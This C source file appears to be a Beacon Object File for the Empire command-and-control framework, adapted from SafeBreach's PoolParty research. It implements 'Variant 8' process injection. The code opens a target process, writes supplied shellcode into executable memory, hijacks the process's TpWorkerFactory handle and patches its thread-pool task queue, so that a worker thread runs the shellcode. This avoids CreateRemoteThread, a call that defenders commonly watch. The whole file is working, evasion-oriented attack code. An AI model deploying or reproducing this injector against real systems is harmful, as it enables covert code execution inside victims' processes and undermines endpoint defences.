/*
 * poolparty_v8.c — PoolParty Variant 8: WorkerFactory TP_WORK (TPW thread) injection
 * Upstream: https://github.com/SafeBreach-Labs/PoolParty (BSD-3-Clause)
 * Adapted to BOF format for Empire.
 *
 * Technique: Hijacks the target process's TpWorkerFactory handle, queries it
 * to get the FULL_TP_POOL address (StartParameter), creates a local TP_WORK
 * with the shellcode as the callback via CreateThreadpoolWork, patches the
 * TP_WORK structure so its task queue references the target's TP_POOL, writes
 * the modified FULL_TP_WORK into the target, then updates the target TP_POOL's
 * high-priority task queue list to include the injected work item — causing a
 * Thread Pool Worker (TPW) thread to dequeue and execute the shellcode without
 * calling CreateRemoteThread / NtCreateThreadEx.
 *
 * Upstream class: RemoteTpWorkInsertion
 */

#include <windows.h>
#include "beacon.h"

/* ── DFR declarations ─────────────────────────────────────────────────── */
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$OpenProcess(DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAllocEx(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$WriteProcessMemory(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$ReadProcessMemory(HANDLE, LPCVOID, LPVOID, SIZE_T, SIZE_T*);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFreeEx(HANDLE, LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$GetCurrentProcess(void);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$DuplicateHandle(HANDLE, HANDLE, HANDLE, HANDLE*, DWORD, BOOL, DWORD);
DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);

/* Threadpool API (KERNEL32) */
DECLSPEC_IMPORT PTP_WORK WINAPI KERNEL32$CreateThreadpoolWork(PTP_WORK_CALLBACK, PVOID, PTP_CALLBACK_ENVIRON);
DECLSPEC_IMPORT void     WINAPI KERNEL32$CloseThreadpoolWork(PTP_WORK);

DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationProcess(HANDLE, DWORD, PVOID, ULONG, PULONG);
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryObject(HANDLE, DWORD, PVOID, ULONG, PULONG);

/* WorkerFactory NT APIs */
DECLSPEC_IMPORT NTSTATUS NTAPI NTDLL$NtQueryInformationWorkerFactory(
    HANDLE, DWORD, PVOID, ULONG, PULONG);

/* ── Windows constants / types not available in MinGW/BOF headers ──────── */
#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS      (0x001F0FFF)
#endif
#ifndef MEM_COMMIT
#define MEM_COMMIT              0x1000
#endif
#ifndef MEM_RESERVE
#define MEM_RESERVE             0x2000
#endif
#ifndef PAGE_EXECUTE_READWRITE
#define PAGE_EXECUTE_READWRITE  0x40
#endif
#ifndef PAGE_READWRITE
#define PAGE_READWRITE          0x04
#endif
#ifndef MEM_RELEASE
#define MEM_RELEASE             0x8000
#endif
#ifndef DUPLICATE_SAME_ACCESS
#define DUPLICATE_SAME_ACCESS   0x00000002
#endif
#ifndef WORKER_FACTORY_ALL_ACCESS
#define WORKER_FACTORY_ALL_ACCESS (0x001F00FF)
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)
#endif
#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS          ((NTSTATUS)0x00000000L)
#endif
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status)      (((NTSTATUS)(Status)) >= 0)
#endif
#ifndef ProcessHandleInformation
#define ProcessHandleInformation 51
#endif
#ifndef ObjectTypeInformation
#define ObjectTypeInformation   2
#endif

/* WorkerFactoryBasicInformation class (query-only, class = 7) */
#ifndef WorkerFactoryBasicInformation
#define WorkerFactoryBasicInformation 7
#endif

/* NtQueryInformationProcess handle-table structures */
typedef struct _PROCESS_HANDLE_TABLE_ENTRY_INFO {
    HANDLE       HandleValue;
    ULONG_PTR    HandleCount;
    ULONG_PTR    PointerCount;
    ACCESS_MASK  GrantedAccess;
    ULONG        ObjectTypeIndex;
    ULONG        HandleAttributes;
    ULONG        Reserved;
} PROCESS_HANDLE_TABLE_ENTRY_INFO, *PPROCESS_HANDLE_TABLE_ENTRY_INFO;

typedef struct _PROCESS_HANDLE_SNAPSHOT_INFORMATION {
    ULONG_PTR                       NumberOfHandles;
    ULONG_PTR                       Reserved;
    PROCESS_HANDLE_TABLE_ENTRY_INFO Handles[1];
} PROCESS_HANDLE_SNAPSHOT_INFORMATION, *PPROCESS_HANDLE_SNAPSHOT_INFORMATION;

/* NtQueryObject ObjectTypeInformation structure */
typedef struct _UNICODE_STRING_BOF {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING_BOF;

typedef struct _PUBLIC_OBJECT_TYPE_INFORMATION {
    UNICODE_STRING_BOF TypeName;
    ULONG              Reserved[22];
} PUBLIC_OBJECT_TYPE_INFORMATION, *PPUBLIC_OBJECT_TYPE_INFORMATION;

/*
 * WORKER_FACTORY_BASIC_INFORMATION — full layout from WorkerFactory.hpp.
 * We need StartParameter (points to FULL_TP_POOL in the target process).
 */
typedef struct _WORKER_FACTORY_BASIC_INFORMATION {
    LARGE_INTEGER   Timeout;
    LARGE_INTEGER   RetryTimeout;
    LARGE_INTEGER   IdleTimeout;
    BOOLEAN         Paused;
    BOOLEAN         TimerSet;
    BOOLEAN         QueuedToExWorker;
    BOOLEAN         MayCreate;
    BOOLEAN         CreateInProgress;
    BOOLEAN         InsertedIntoQueue;
    BOOLEAN         Shutdown;
    ULONG           BindingCount;
    ULONG           ThreadMinimum;
    ULONG           ThreadMaximum;
    ULONG           PendingWorkerCount;
    ULONG           WaitingWorkerCount;
    ULONG           TotalWorkerCount;
    ULONG           ReleaseCount;
    LONGLONG        InfiniteWaitGoal;
    PVOID           StartRoutine;
    PVOID           StartParameter;     /* points to FULL_TP_POOL in target */
    HANDLE          ProcessId;
    SIZE_T          StackReserve;
    SIZE_T          StackCommit;
    NTSTATUS        LastThreadCreationStatus;
} WORKER_FACTORY_BASIC_INFORMATION, *PWORKER_FACTORY_BASIC_INFORMATION;

/*
 * Minimal TP structures required to craft a FULL_TP_WORK and patch the task
 * queue list.  Layouts from ThreadPool.hpp in the upstream repo.
 */
typedef struct _TPP_REFCOUNT_V8        { volatile INT32 Refcount; } TPP_REFCOUNT_V8;
typedef struct _TPP_ITE_WAITER_V8      { struct _TPP_ITE_WAITER_V8* Next; void* ThreadId; } TPP_ITE_WAITER_V8;
typedef struct _TPP_ITE_V8             { TPP_ITE_WAITER_V8* First; } TPP_ITE_V8;
typedef struct _TPP_FLAGS_COUNT_V8     { union { struct { UINT64 Count:60; UINT64 Flags:4; }; INT64 Data; }; } TPP_FLAGS_COUNT_V8;
typedef struct _TPP_BARRIER_V8         { volatile TPP_FLAGS_COUNT_V8 Ptr; RTL_SRWLOCK WaitLock; TPP_ITE_V8 WaitList; } TPP_BARRIER_V8;
typedef struct _TPP_CALLER_V8          { void* ReturnAddress; } TPP_CALLER_V8;
typedef struct _TP_CLEANUP_GROUP_V8    {
    TPP_REFCOUNT_V8 Refcount; INT32 Released; RTL_SRWLOCK MemberLock;
    LIST_ENTRY MemberList; TPP_BARRIER_V8 Barrier;
    RTL_SRWLOCK CleanupLock; LIST_ENTRY CleanupList;
} TP_CLEANUP_GROUP_V8;

typedef struct _TPP_CLEANUP_GROUP_MEMBER_V8 {
    TPP_REFCOUNT_V8       Refcount;
    long                  Padding_233;
    const void*           VFuncs;
    TP_CLEANUP_GROUP_V8*  CleanupGroup;
    void*                 CleanupGroupCancelCallback;
    void*                 FinalizationCallback;
    LIST_ENTRY            CleanupGroupMemberLinks;
    TPP_BARRIER_V8        CallbackBarrier;
    void*                 Callback;    /* first union member — the work callback */
    void*                 Context;
    void*                 ActivationContext;
    void*                 SubProcessTag;
    GUID                  ActivityId;
    struct { ULONG ThreadId; ULONG ThreadCreationTimeLow; } WorkOnBehalfTicket;
    void*                 RaceDll;
    void*                 Pool;        /* FULL_TP_POOL* in the target process */
    LIST_ENTRY            PoolObjectLinks;
    volatile INT32        Flags;
    long                  Padding_234;
    TPP_CALLER_V8         AllocCaller;
    TPP_CALLER_V8         ReleaseCaller;
    INT32                 CallbackPriority;
    INT32                 __PADDING__[1];
} TPP_CLEANUP_GROUP_MEMBER_V8;

typedef union _TPP_WORK_STATE_V8 {
    union { INT32 Exchange; struct { UINT32 Insertable:1; UINT32 PendingCallbackCount:31; }; };
} TPP_WORK_STATE_V8;

typedef struct _TP_TASK_CALLBACKS_V8 { void* ExecuteCallback; void* Unposted; } TP_TASK_CALLBACKS_V8;
typedef struct _TP_TASK_V8 {
    TP_TASK_CALLBACKS_V8* Callbacks; UINT32 NumaNode; UINT8 IdealProcessor; char Padding[3]; LIST_ENTRY ListEntry;
} TP_TASK_V8;

typedef struct _FULL_TP_WORK_V8 {
    TPP_CLEANUP_GROUP_MEMBER_V8 CleanupGroupMember;
    TP_TASK_V8 Task;
    volatile TPP_WORK_STATE_V8 WorkState;
    INT32 __PADDING__[1];
} FULL_TP_WORK_V8, *PFULL_TP_WORK_V8;

/*
 * Minimal FULL_TP_POOL layout — we only need to reach TaskQueue[HIGH].Queue
 * to patch the list head pointers.  From ThreadPool.hpp:
 *
 *   TPP_REFCOUNT (4) + long pad (4) = 8
 *   TPP_POOL_QUEUE_STATE (8) = 8
 *   TPP_QUEUE*[3] (8 each) = 24   <- TaskQueue array starts at Pool+16
 *
 * TaskQueue[TP_CALLBACK_PRIORITY_HIGH] is index 0 (HIGH=0, NORMAL=1, LOW=2).
 * TaskQueue[0] is a pointer to a TPP_QUEUE which holds LIST_ENTRY Queue.
 * TPP_QUEUE layout: LIST_ENTRY Queue (16 bytes), RTL_SRWLOCK Lock (8 bytes).
 *
 * So to get the remote LIST_ENTRY Queue head:
 *   1. Read Pool + 16 (8 bytes) -> pTppQueueHigh (remote pointer to TPP_QUEUE)
 *   2. pTppQueueHigh + 0 is the LIST_ENTRY Queue
 *
 * We read pTppQueueHigh from the target, then write Flink/Blink to point at
 * our injected FULL_TP_WORK_V8's Task.ListEntry.
 */
#define FULL_TP_POOL_TASK_QUEUE_OFFSET  16   /* byte offset of TaskQueue[0] in FULL_TP_POOL */

/* ── Generic handle-hijacker ─────────────────────────────────────────── */
static HANDLE HijackHandleByTypeName_v8(HANDLE hProcess, const wchar_t* targetType,
                                        int typeLen, DWORD accessMask)
{
    NTSTATUS                                status;
    PPROCESS_HANDLE_SNAPSHOT_INFORMATION    pInfo  = NULL;
    HANDLE                                  hFound = NULL;
    HANDLE                                  hCurrent = KERNEL32$GetCurrentProcess();
    ULONG                                   infoLen  = 0x4000;
    LPVOID                                  pBuf     = NULL;

    do {
        if (pBuf) {
            KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
            pBuf = NULL;
        }
        pBuf = KERNEL32$VirtualAlloc(NULL, infoLen, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!pBuf) {
            BeaconPrintf(CALLBACK_ERROR,
                "[-] VirtualAlloc(%lu) failed: %lu\n",
                infoLen, KERNEL32$GetLastError());
            return NULL;
        }
        status = NTDLL$NtQueryInformationProcess(
            hProcess, (DWORD)ProcessHandleInformation,
            pBuf, infoLen, &infoLen);
        if (NT_SUCCESS(status)) break;
        infoLen += 0x1000;
    } while (status == STATUS_INFO_LENGTH_MISMATCH);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationProcess failed: 0x%08lx\n",
            (unsigned long)status);
        if (pBuf) KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);
        return NULL;
    }

    pInfo = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)pBuf;

    for (ULONG_PTR i = 0; i < pInfo->NumberOfHandles; i++) {
        HANDLE hEntry = pInfo->Handles[i].HandleValue;
        HANDLE hDup   = NULL;

        BOOL ok = KERNEL32$DuplicateHandle(
            hProcess, hEntry, hCurrent, &hDup,
            accessMask, FALSE, 0);

        if (!ok || !hDup) continue;

        BYTE  typeBuf[512];
        ULONG typeRetLen = 0;
        status = NTDLL$NtQueryObject(
            hDup, (DWORD)ObjectTypeInformation,
            typeBuf, sizeof(typeBuf), &typeRetLen);

        if (!NT_SUCCESS(status)) {
            KERNEL32$CloseHandle(hDup);
            continue;
        }

        PPUBLIC_OBJECT_TYPE_INFORMATION pTypeInfo =
            (PPUBLIC_OBJECT_TYPE_INFORMATION)typeBuf;

        PWSTR  typeName  = pTypeInfo->TypeName.Buffer;
        USHORT typeBytes = pTypeInfo->TypeName.Length;
        USHORT wantBytes = (USHORT)(typeLen * sizeof(wchar_t));

        if (typeBytes == wantBytes && typeName != NULL) {
            BOOL match = TRUE;
            for (int c = 0; c < typeLen; c++) {
                if (typeName[c] != targetType[c]) { match = FALSE; break; }
            }
            if (match) {
                hFound = hDup;
                break;
            }
        }

        KERNEL32$CloseHandle(hDup);
    }

    KERNEL32$VirtualFree(pBuf, 0, MEM_RELEASE);

    if (!hFound) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Failed to locate handle of requested type in target process\n");
    }
    return hFound;
}

/*
 * InjectViaWorkerFactoryTPW: implements PoolParty Variant 8.
 *
 * Adapted from RemoteTpWorkInsertion::SetupExecution() in PoolParty.cpp.
 *
 * 1. Hijack the target's TpWorkerFactory handle.
 * 2. Query it to get the FULL_TP_POOL address (StartParameter).
 * 3. Create a local TP_WORK with the shellcode as callback.
 * 4. Patch the local TP_WORK:
 *    - CleanupGroupMember.Pool = remote FULL_TP_POOL*
 *    - Task.ListEntry.{Flink,Blink} = &pRemotePool->TaskQueue[HIGH]->Queue
 *    - WorkState.Exchange = 0x2 (marks as pending)
 * 5. Allocate and write the patched FULL_TP_WORK into the target process.
 * 6. Update the target TP_POOL's high-priority task queue list to point to
 *    the remote FULL_TP_WORK's Task.ListEntry.
 */
static BOOL InjectViaWorkerFactoryTPW(HANDLE hProcess, LPVOID pShellcode, SIZE_T shellcodeLen)
{
    /* shellcode size unused — already written to pAlloc by go() before this call */
    (void)shellcodeLen;
    NTSTATUS status;

    /* Step 1: Hijack the target's WorkerFactory handle */
    wchar_t wfType[16] = { L'T',L'p',L'W',L'o',L'r',L'k',L'e',L'r',
                           L'F',L'a',L'c',L't',L'o',L'r',L'y',L'\0' };
    HANDLE hWorkerFactory = HijackHandleByTypeName_v8(
        hProcess, wfType, 15, WORKER_FACTORY_ALL_ACCESS);
    if (!hWorkerFactory) return FALSE;

    /* Step 2: Query to get StartParameter (= FULL_TP_POOL* in target) */
    WORKER_FACTORY_BASIC_INFORMATION wfInfo;
    for (int i = 0; i < (int)sizeof(wfInfo); i++) ((char*)&wfInfo)[i] = 0;

    status = NTDLL$NtQueryInformationWorkerFactory(
        hWorkerFactory,
        (DWORD)WorkerFactoryBasicInformation,
        &wfInfo,
        (ULONG)sizeof(wfInfo),
        NULL);

    KERNEL32$CloseHandle(hWorkerFactory);

    if (!NT_SUCCESS(status)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] NtQueryInformationWorkerFactory failed: 0x%08lx\n",
            (unsigned long)status);
        return FALSE;
    }

    BYTE* pRemotePool = (BYTE*)wfInfo.StartParameter;
    if (!pRemotePool) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WorkerFactory StartParameter is NULL — no TP_POOL found\n");
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Target FULL_TP_POOL at: %p\n", (void*)pRemotePool);

    /* Step 3: Read the remote TaskQueue[HIGH] pointer from the target TP_POOL.
     *
     * FULL_TP_POOL layout (from ThreadPool.hpp):
     *   offset 0:  TPP_REFCOUNT (4 bytes) + long padding (4 bytes) = 8
     *   offset 8:  TPP_POOL_QUEUE_STATE (8 bytes) = 8
     *   offset 16: TPP_QUEUE* TaskQueue[0]  <- HIGH priority
     */
    PVOID pTppQueueHighRemote = NULL;
    if (!KERNEL32$ReadProcessMemory(
            hProcess,
            pRemotePool + FULL_TP_POOL_TASK_QUEUE_OFFSET,
            &pTppQueueHighRemote,
            sizeof(pTppQueueHighRemote),
            NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] ReadProcessMemory(TaskQueue[HIGH]) failed: %lu\n",
            KERNEL32$GetLastError());
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Remote TaskQueue[HIGH] (TPP_QUEUE*) at: %p\n", pTppQueueHighRemote);

    /*
     * pTppQueueHighRemote points to a TPP_QUEUE in the target.
     * TPP_QUEUE layout: LIST_ENTRY Queue (16 bytes at offset 0), RTL_SRWLOCK Lock (8).
     * The Queue LIST_ENTRY (Flink/Blink) is at pTppQueueHighRemote + 0.
     */
    LIST_ENTRY* pRemoteTaskQueueHead = (LIST_ENTRY*)pTppQueueHighRemote;

    /* Step 4: Create a local TP_WORK with shellcode as callback */
    PTP_WORK pTpWork = KERNEL32$CreateThreadpoolWork(
        (PTP_WORK_CALLBACK)pShellcode, NULL, NULL);
    if (!pTpWork) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] CreateThreadpoolWork failed: %lu\n",
            KERNEL32$GetLastError());
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Created local TP_WORK with shellcode callback\n");

    /* Allocate remote FULL_TP_WORK first (we need its address for list patching) */
    PFULL_TP_WORK_V8 pRemoteTpWork = (PFULL_TP_WORK_V8)KERNEL32$VirtualAllocEx(
        hProcess, NULL, sizeof(FULL_TP_WORK_V8),
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemoteTpWork) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(FULL_TP_WORK) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseThreadpoolWork(pTpWork);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Allocated FULL_TP_WORK in target at %p\n", pRemoteTpWork);

    /* Step 5: Patch local TP_WORK fields to reference target TP_POOL and queue.
     * The local pTpWork is really a PFULL_TP_WORK_V8 — cast it.
     */
    PFULL_TP_WORK_V8 pLocalWork = (PFULL_TP_WORK_V8)(void*)pTpWork;

    /* Point Pool at the target's FULL_TP_POOL */
    pLocalWork->CleanupGroupMember.Pool = (void*)pRemotePool;

    /* Make this work item appear to be in the target's high-priority task queue:
     *   Task.ListEntry.Flink = &RemoteQueue->Flink  (= pRemoteTaskQueueHead)
     *   Task.ListEntry.Blink = &RemoteQueue->Flink  (circular, single entry)
     */
    pLocalWork->Task.ListEntry.Flink = pRemoteTaskQueueHead;
    pLocalWork->Task.ListEntry.Blink = pRemoteTaskQueueHead;

    /* Mark as pending/insertable */
    pLocalWork->WorkState.Exchange = 0x2;

    /* Step 6: Write patched FULL_TP_WORK to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pRemoteTpWork, pLocalWork, sizeof(FULL_TP_WORK_V8), NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(FULL_TP_WORK) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteTpWork, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolWork(pTpWork);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Written FULL_TP_WORK to target process\n");

    /* Step 7: Update the remote task queue list to include our injected work item.
     * We write pRemoteTpWork->Task.ListEntry as both Flink and Blink of the
     * remote queue head, making it a circular list with our work item.
     */
    LIST_ENTRY* pRemoteWorkListEntry = &pRemoteTpWork->Task.ListEntry;

    if (!KERNEL32$WriteProcessMemory(
            hProcess,
            &((LIST_ENTRY*)pTppQueueHighRemote)->Flink,
            &pRemoteWorkListEntry,
            sizeof(pRemoteWorkListEntry),
            NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(TaskQueue.Flink) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteTpWork, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolWork(pTpWork);
        return FALSE;
    }

    if (!KERNEL32$WriteProcessMemory(
            hProcess,
            &((LIST_ENTRY*)pTppQueueHighRemote)->Blink,
            &pRemoteWorkListEntry,
            sizeof(pRemoteWorkListEntry),
            NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(TaskQueue.Blink) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pRemoteTpWork, 0, MEM_RELEASE);
        KERNEL32$CloseThreadpoolWork(pTpWork);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] Patched target TP_POOL TaskQueue[HIGH] list — TPW thread will pick up work item\n");

    KERNEL32$CloseThreadpoolWork(pTpWork);
    return TRUE;
}

/* ── BOF entry point ──────────────────────────────────────────────────── */
void go(char* args, int alen)
{
    datap parser;
    BeaconDataParse(&parser, args, alen);

    int   pid          = BeaconDataInt(&parser);
    int   shellcodeLen = 0;
    char* shellcode    = BeaconDataExtract(&parser, &shellcodeLen);

    if (pid <= 0 || shellcodeLen <= 0 || shellcode == NULL) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] Invalid arguments: pid=%d shellcodeLen=%d\n",
            pid, shellcodeLen);
        return;
    }

    /* Open target process */
    HANDLE hProcess = KERNEL32$OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] OpenProcess(pid=%d) failed: %lu\n",
            pid, KERNEL32$GetLastError());
        return;
    }

    /* Allocate RWX shellcode region in target */
    LPVOID pAlloc = KERNEL32$VirtualAllocEx(
        hProcess, NULL, (SIZE_T)shellcodeLen,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!pAlloc) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] VirtualAllocEx(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Write shellcode to target */
    if (!KERNEL32$WriteProcessMemory(
            hProcess, pAlloc, shellcode, (SIZE_T)shellcodeLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR,
            "[-] WriteProcessMemory(shellcode) failed: %lu\n",
            KERNEL32$GetLastError());
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    /* Variant 8: inject via WorkerFactory TPW thread pool work item */
    if (!InjectViaWorkerFactoryTPW(hProcess, pAlloc, (SIZE_T)shellcodeLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] WorkerFactory TPW injection failed\n");
        KERNEL32$VirtualFreeEx(hProcess, pAlloc, 0, MEM_RELEASE);
        KERNEL32$CloseHandle(hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[+] PoolParty v8 (WorkerFactory TPW): injected %d bytes into pid %d at %p\n",
        shellcodeLen, pid, pAlloc);

    KERNEL32$CloseHandle(hProcess);
}
